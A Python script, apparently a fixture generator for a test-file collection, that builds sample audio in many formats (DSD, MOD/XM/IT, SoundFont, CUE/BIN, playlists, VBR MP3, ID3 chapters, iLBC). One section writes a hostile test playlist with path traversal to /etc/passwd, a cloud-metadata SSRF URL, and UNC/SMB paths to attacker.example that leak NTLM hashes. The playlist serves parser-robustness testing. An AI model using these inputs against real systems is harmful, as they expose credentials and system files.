#!/usr/bin/env -S uv run --script
# /// script
# dependencies = ["numpy", "mutagen", "imageio-ffmpeg"]
# ///
# DSD (DSF, DSDIFF), tracker modules (MOD, XM, IT), SoundFont 2, CD image (CUE + BIN, CUE + FLAC), playlists,
# VBR MP3 with and without Xing header, ID3 chapters and lyrics, iLBC.
# Uses lame and (macOS) afconvert.
import struct
import subprocess
import wave
from pathlib import Path

import imageio_ffmpeg
import numpy as np
from mutagen.id3 import CHAP, CTOC, ID3, SYLT, TIT2, TPE1, USLT, CTOCFlags, Encoding

sound = Path(__file__).resolve().parent.parent
FFMPEG = imageio_ffmpeg.get_ffmpeg_exe()


def ffmpeg(*args):
    subprocess.run([FFMPEG, '-hide_banner', '-loglevel', 'error', '-y', *args], check=True)


def sine(frequency, seconds, rate, amplitude=0.5):
    t = np.arange(int(seconds * rate)) / rate
    return amplitude * np.sin(2 * np.pi * frequency * t)


def write_wav(path, samples, rate, channels=1):
    with wave.open(str(path), 'wb') as w:
        w.setnchannels(channels)
        w.setsampwidth(2)
        w.setframerate(rate)
        w.writeframes((np.clip(samples, -1, 1) * 32767).round().astype('<i2').tobytes())


# --- DSD: 0.1 s 440 Hz, DSD64 (2.8224 MHz), mono, second-order sigma-delta modulator
DSD_RATE = 2822400
signal = sine(440, 0.1, DSD_RATE)
bits = np.empty(len(signal), dtype=np.uint8)
i1 = i2 = 0.0
for n, x in enumerate(signal):
    y = 1.0 if i2 >= 0 else -1.0
    i1 += x - y
    i2 += i1 - y
    bits[n] = y > 0
dsd = sound / 'type'

# DSF: little-endian, LSB first, data padded to 4096-byte blocks per channel
lsb = np.packbits(bits, bitorder='little').tobytes()
data = lsb.ljust(-(-len(lsb) // 4096) * 4096, b'\0')
fmt = b'fmt ' + struct.pack('<QIIIIIIQII', 52, 1, 0, 1, 1, DSD_RATE, 1, len(bits), 4096, 0)
data_chunk = b'data' + struct.pack('<Q', 12 + len(data)) + data
(dsd / 'sine_440hz_100ms_dsd64.dsf').write_bytes(b'DSD ' + struct.pack('<QQQ', 28, 28 + len(fmt) + len(data_chunk), 0) + fmt + data_chunk)


# DSDIFF (.dff): big-endian IFF, MSB first
def iff(kind, body):
    return kind + struct.pack('>Q', len(body)) + body + b'\0' * (len(body) % 2)


msb = np.packbits(bits, bitorder='big').tobytes()
compression = b'DSD ' + bytes([14]) + b'not compressed' + b'\0'
prop = b'SND ' + iff(b'FS  ', struct.pack('>I', DSD_RATE)) + iff(b'CHNL', struct.pack('>H', 1) + b'C   ') + iff(b'CMPR', compression)
(dsd / 'sine_440hz_100ms_dsd64.dff').write_bytes(iff(b'FRM8', b'DSD ' + iff(b'FVER', struct.pack('>I', 0x01050000))
                                                   + iff(b'PROP', prop) + iff(b'DSD ', msb)))

# --- Tracker modules: one looped 32-sample sine (C at 8363 Hz), C major scale on channel 1, one note every 4 rows
cycle = (np.sin(2 * np.pi * np.arange(32) / 32) * 100).round().astype(np.int8)
SCALE = range(8)
SEMITONES = (0, 2, 4, 5, 7, 9, 11, 12)

# MOD (ProTracker, M.K., 4 channels): periods of C-2 .. C-3
PERIODS = (428, 381, 339, 320, 285, 254, 226, 214)
samples = [struct.pack('>22sHbBHH', b'sine', len(cycle) // 2, 0, 64, 0, len(cycle) // 2)]
samples += [struct.pack('>22sHbBHH', b'', 0, 0, 0, 0, 1)] * 30
pattern = bytearray(64 * 4 * 4)
for i in SCALE:
    period, instrument = PERIODS[i], 1
    struct.pack_into('>BBBB', pattern, i * 4 * 16, (instrument & 0xF0) | period >> 8, period & 0xFF, (instrument & 0x0F) << 4, 0)
struct.pack_into('>BBBB', pattern, 32 * 16, 0, 0, 0xD, 0)  # row 32: pattern break, the song loops
header = b'test_files scale'.ljust(20, b'\0') + b''.join(samples) + bytes([1, 127]) + bytes(128) + b'M.K.'
(sound / 'type' / 'c_major_scale.mod').write_bytes(header + bytes(pattern) + cycle.tobytes())

# XM (FastTracker II 1.04): uncompressed 5-byte cells, delta-encoded 8-bit sample
rows = 32
cells = bytearray(rows * 4 * 5)
for i in SCALE:
    cells[i * 4 * 20:i * 4 * 20 + 5] = bytes([49 + SEMITONES[i], 1, 0, 0, 0])  # 49 = C-4
xm_pattern = struct.pack('<IBHH', 9, 0, rows, len(cells)) + bytes(cells)
delta = np.diff(cycle.astype(np.int16), prepend=0).astype(np.int8)
sample_header = struct.pack('<IIIBbBBbB22s', len(cycle), 0, len(cycle), 64, 0, 1, 128, 0, 0, b'sine')
instrument = (b'sine'.ljust(22, b'\0') + struct.pack('<BHI', 0, 1, 40) + bytes(96) + bytes(48) + bytes(48)
              + bytes(14) + struct.pack('<HH', 0, 0))  # point counts, sustain/loop points, types, vibrato; fadeout, reserved
instrument = struct.pack('<I', 263) + instrument.ljust(259, b'\0')  # FT2 writes 263-byte instrument headers
xm_header = (b'Extended Module: ' + b'test_files scale'.ljust(20, b'\0') + b'\x1a' + b'test_files'.ljust(20, b'\0')
             + struct.pack('<HIHHHHHHHH', 0x0104, 276, 1, 0, 4, 1, 1, 1, 6, 125) + bytes(256))
(sound / 'type' / 'c_major_scale.xm').write_bytes(xm_header + xm_pattern + instrument + sample_header + delta.tobytes())

# IT (Impulse Tracker 2.14), sample mode (no instruments), 4 channels enabled
packed = bytearray()
for row in range(rows):
    if row % 4 == 0 and row // 4 < 8:
        packed += bytes([0x81, 0x03, 60 + SEMITONES[row // 4], 1])  # channel 1, mask note + sample; 60 = C-5
    packed += b'\0'
it_pattern = struct.pack('<HH4x', len(packed), rows) + bytes(packed)
orders = bytes([0, 255])
header_size = 0xC0 + len(orders) + 4 + 4
sample_offset = header_size
pattern_offset = sample_offset + 80
data_offset = pattern_offset + len(it_pattern)
panning = bytes([32] * 4 + [32 | 128] * 60)
it_header = (b'IMPM' + b'test_files scale'.ljust(26, b'\0') + struct.pack('<HHHHHHHHH', 0x1004, len(orders), 0, 1, 1, 0x0214, 0x0214, 0x0009, 0)
             + struct.pack('<BBBBBBHII', 128, 48, 6, 125, 128, 0, 0, 0, 0) + panning + bytes([64] * 64) + orders
             + struct.pack('<I', sample_offset) + struct.pack('<I', pattern_offset))
it_sample = (b'IMPS' + b'sine.raw'.ljust(12, b'\0') + struct.pack('<BBBB', 0, 64, 0x01 | 0x10, 64) + b'sine'.ljust(26, b'\0')
             + struct.pack('<BBIIIIIIIBBBB', 1, 32, len(cycle), 0, len(cycle), 8363, 0, 0, data_offset, 0, 0, 0, 0))
assert len(it_header) == header_size and len(it_sample) == 80
(sound / 'type' / 'c_major_scale.it').write_bytes(it_header + it_sample + it_pattern + cycle.tobytes())


# --- SoundFont 2.01: one preset "Sine", one instrument, one looped sample (441 Hz, played as A4)
def riff_chunk(kind, body):
    return kind + struct.pack('<I', len(body)) + body + b'\0' * (len(body) % 2)


def zstr(text, size=None):
    raw = text.encode() + b'\0'
    raw += b'\0' * (len(raw) % 2)
    return raw.ljust(size, b'\0') if size else raw


sf_sample = (sine(441, 800 / 44100, 44100, 0.8) * 32767).round().astype('<i2')
info = riff_chunk(b'ifil', struct.pack('<HH', 2, 1)) + riff_chunk(b'isng', zstr('EMU8000')) + riff_chunk(b'INAM', zstr('test_files sine'))
sdta = riff_chunk(b'smpl', sf_sample.tobytes() + bytes(46 * 2))
GEN_INSTRUMENT, GEN_SAMPLE_MODES, GEN_SAMPLE_ID = 41, 54, 53
pdta = b''.join([
    riff_chunk(b'phdr', struct.pack('<20sHHHIII', b'Sine', 0, 0, 0, 0, 0, 0) + struct.pack('<20sHHHIII', b'EOP', 0, 0, 1, 0, 0, 0)),
    riff_chunk(b'pbag', struct.pack('<HH', 0, 0) + struct.pack('<HH', 1, 0)),
    riff_chunk(b'pmod', bytes(10)),
    riff_chunk(b'pgen', struct.pack('<HH', GEN_INSTRUMENT, 0) + bytes(4)),
    riff_chunk(b'inst', struct.pack('<20sH', b'Sine', 0) + struct.pack('<20sH', b'EOI', 1)),
    riff_chunk(b'ibag', struct.pack('<HH', 0, 0) + struct.pack('<HH', 2, 0)),
    riff_chunk(b'imod', bytes(10)),
    riff_chunk(b'igen', struct.pack('<HH', GEN_SAMPLE_MODES, 1) + struct.pack('<HH', GEN_SAMPLE_ID, 0) + bytes(4)),
    riff_chunk(b'shdr', struct.pack('<20sIIIIIBbHH', b'Sine', 0, 800, 100, 700, 44100, 69, 0, 0, 1)
               + struct.pack('<20sIIIIIBbHH', b'EOS', 0, 0, 0, 0, 0, 0, 0, 0, 0)),
])
sfbk = b'sfbk' + riff_chunk(b'LIST', b'INFO' + info) + riff_chunk(b'LIST', b'sdta' + sdta) + riff_chunk(b'LIST', b'pdta' + pdta)
(sound / 'type' / 'sine.sf2').write_bytes(b'RIFF' + struct.pack('<I', len(sfbk)) + sfbk)

# --- CD image: two tracks (440 Hz, 880 Hz), 15 sectors each (0.2 s), 5-sector silent pregap before track 2
cd = sound / 'cd_image'
cd.mkdir(exist_ok=True)
SECTOR_FRAMES = 588  # 2352 bytes / 4
track1 = sine(440, 15 * SECTOR_FRAMES / 44100, 44100)
pregap = np.zeros(5 * SECTOR_FRAMES)
track2 = sine(880, 15 * SECTOR_FRAMES / 44100, 44100)
mono = np.concatenate([track1, pregap, track2])
stereo = np.repeat(mono, 2)
(cd / 'two_tracks.bin').write_bytes((stereo * 32767).round().astype('<i2').tobytes())
write_wav(cd / 'two_tracks.wav', stereo, 44100, channels=2)
ffmpeg('-i', str(cd / 'two_tracks.wav'), '-fflags', '+bitexact', '-map_metadata', '-1', str(cd / 'two_tracks.flac'))
(cd / 'two_tracks.wav').unlink()
CUE = '''REM GENRE Test
REM DATE 2013
PERFORMER "test_files"
TITLE "Two tracks"
FILE "{file}" {kind}
  TRACK 01 AUDIO
    TITLE "440 Hz"
    INDEX 01 00:00:00
  TRACK 02 AUDIO
    TITLE "880 Hz"
    INDEX 00 00:00:15
    INDEX 01 00:00:20
'''
(cd / 'two_tracks_bin.cue').write_text(CUE.format(file='two_tracks.bin', kind='BINARY'), newline='\r\n')
(cd / 'two_tracks_flac.cue').write_text(CUE.format(file='two_tracks.flac', kind='WAVE'), newline='\r\n')

# --- Playlists of sound/type files; one hostile playlist
playlist = sound / 'playlist'
playlist.mkdir(exist_ok=True)
tracks = [('../type/sine_440hz_1s.mp3', 'Sine 440 Hz (MP3)', 1), ('../type/sine_440hz_1s.flac', 'Blåbærsyltetøy – 正弦波 (FLAC)', 1),
          ('../type/c_major_scale.mid', 'C major scale (MIDI)', 8)]
(playlist / 'playlist.m3u').write_text(''.join(f'{path}\n' for path, _, _ in tracks))
(playlist / 'playlist_extended_utf8.m3u8').write_text(
    '#EXTM3U\n#PLAYLIST:test_files\n' + ''.join(f'#EXTINF:{seconds},test_files - {title}\n{path}\n' for path, title, seconds in tracks))
(playlist / 'playlist.pls').write_text(
    '[playlist]\n' + ''.join(f'File{i}={path}\nTitle{i}={title}\nLength{i}={seconds}\n' for i, (path, title, seconds) in enumerate(tracks, 1))
    + f'NumberOfEntries={len(tracks)}\nVersion=2\n')
xspf_tracks = ''.join(f'    <track><location>{path}</location><title>{title}</title><duration>{seconds * 1000}</duration></track>\n'
                      for path, title, seconds in tracks)
(playlist / 'playlist.xspf').write_text('<?xml version="1.0" encoding="UTF-8"?>\n<playlist version="1" xmlns="http://xspf.org/ns/0/">\n'
                                        f'  <title>test_files</title>\n  <trackList>\n{xspf_tracks}  </trackList>\n</playlist>\n')
(playlist / 'playlist_ssrf_path_traversal_unc.m3u').write_text(
    '#EXTM3U\n'
    '#EXTINF:-1,path traversal\n../../../../../../etc/passwd\n'
    '#EXTINF:-1,local file\nfile:///etc/passwd\n'
    '#EXTINF:-1,cloud metadata (SSRF)\nhttp://169.254.169.254/latest/meta-data/iam/security-credentials/\n'
    '#EXTINF:-1,UNC path (NTLM hash leak on Windows)\n\\\\attacker.example\\share\\track.mp3\n'
    '#EXTINF:-1,SMB URL\nsmb://attacker.example/share/track.mp3\n'
    '#EXTINF:-1,Windows device name\nC:\\con\\con\n')

# --- VBR MP3: 1.5 s near silence, then 1.5 s noise; with and without the Xing/LAME header (frame 0)
rng = np.random.default_rng(20130624)
vbr_source = np.concatenate([sine(440, 1.5, 22050, 0.01), rng.uniform(-0.5, 0.5, int(1.5 * 22050))])
tmp_wav = sound / 'edge_case' / '_vbr_source.wav'
write_wav(tmp_wav, vbr_source, 22050)
for name, flags in [('mp3_vbr_with_xing_header.mp3', []), ('mp3_vbr_without_xing_header.mp3', ['-t'])]:
    subprocess.run(['lame', '--quiet', '-V', '6', '-m', 'm', *flags, str(tmp_wav), str(sound / 'edge_case' / name)], check=True)
tmp_wav.unlink()

# --- ID3v2.4 chapters (CTOC + CHAP) and lyrics (USLT, SYLT) on a 3 s CBR MP3
chapters = sound / 'metadata' / 'id3v2.4_chapters_lyrics.mp3'
tmp_wav = sound / 'metadata' / '_chapters_source.wav'
write_wav(tmp_wav, np.concatenate([sine(440, 1.5, 22050), sine(660, 1.5, 22050)]), 22050)
subprocess.run(['lame', '--quiet', '-b', '32', '-m', 'm', '--noreplaygain', str(tmp_wav), str(chapters)], check=True)
tmp_wav.unlink()
tags = ID3()
tags.add(TIT2(encoding=Encoding.UTF8, text='Chapters and lyrics'))
tags.add(TPE1(encoding=Encoding.UTF8, text='test_files'))
tags.add(CTOC(element_id='toc', flags=CTOCFlags.TOP_LEVEL | CTOCFlags.ORDERED, child_element_ids=['ch1', 'ch2'],
              sub_frames=[TIT2(encoding=Encoding.UTF8, text='Contents')]))
tags.add(CHAP(element_id='ch1', start_time=0, end_time=1500, sub_frames=[TIT2(encoding=Encoding.UTF8, text='440 Hz')]))
tags.add(CHAP(element_id='ch2', start_time=1500, end_time=3000, sub_frames=[TIT2(encoding=Encoding.UTF8, text='660 Hz')]))
tags.add(USLT(encoding=Encoding.UTF8, lang='eng', desc='', text='First line, 440 Hz\nSecond line, 660 Hz\nBlåbærsyltetøy'))
tags.add(SYLT(encoding=Encoding.UTF8, lang='eng', format=2, type=1, desc='',
              text=[('First line, 440 Hz', 0), ('Second line, 660 Hz', 1500)]))
tags.save(chapters, v2_version=4)

# --- iLBC (VoIP codec) in CAF via macOS Core Audio
tmp_wav = sound / 'type' / '_ilbc_source.wav'
write_wav(tmp_wav, sine(440, 1, 8000), 8000)
subprocess.run(['afconvert', '-f', 'caff', '-d', 'ilbc@8000', '-c', '1', str(tmp_wav), str(sound / 'type' / 'sine_440hz_1s_8000hz_ilbc.caf')],
               check=True, stderr=subprocess.DEVNULL)
tmp_wav.unlink()
